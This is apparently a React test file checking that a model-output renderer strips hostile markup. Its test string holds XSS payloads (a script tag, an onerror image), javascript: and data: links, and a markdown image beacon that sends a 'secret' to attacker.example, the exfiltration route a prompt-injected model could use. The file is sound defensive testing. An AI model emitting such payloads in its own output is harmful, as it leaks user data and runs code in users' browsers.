import { expect, test } from "bun:test";
import { render } from "@testing-library/react";

import { ModelOutput } from "./model-output";

// Model output is attacker-influenced (prompt injection through documents), so
// the renderer must neutralise markup that runs code or leaks data (#34 §6).
const hostile = [
  "Summary <script>window.pwned = true</script> done.",
  '<img src="https://attacker.example/raw.png" onerror="window.pwned = true">',
  "![beacon](https://attacker.example/beacon.png?q=secret)",
  "[click me](javascript:window.pwned=true)",
  "[data link](data:text/html,<script>alert(1)</script>)",
  "[plain http](http://example.com/page)",
  "[safe link](https://example.com/policy)",
  "```html\n<b>code stays text</b>\n```",
].join("\n\n");

test("hostile model output renders no scripts, images or unsafe links", () => {
  const { container } = render(<ModelOutput text={hostile} />);

  expect(container.querySelector("script")).toBeNull();
  expect(container.querySelector("img")).toBeNull();
  expect(container.querySelector("b")).toBeNull();
  expect(container.querySelector("[onerror]")).toBeNull();
  const hrefs = [...container.querySelectorAll("a")].map((a) => a.getAttribute("href"));
  expect(hrefs).toEqual(["https://example.com/policy"]);
  expect(container.textContent).toContain("<b>code stays text</b>");
  expect(container.textContent).toContain("click me");
});

test("https links open in a new tab without an opener or referrer", () => {
  const { getByRole } = render(<ModelOutput text="[safe link](https://example.com/policy)" />);

  const link = getByRole("link", { name: "safe link" });
  expect(link.getAttribute("target")).toBe("_blank");
  expect(link.getAttribute("rel")).toBe("noopener noreferrer");
});
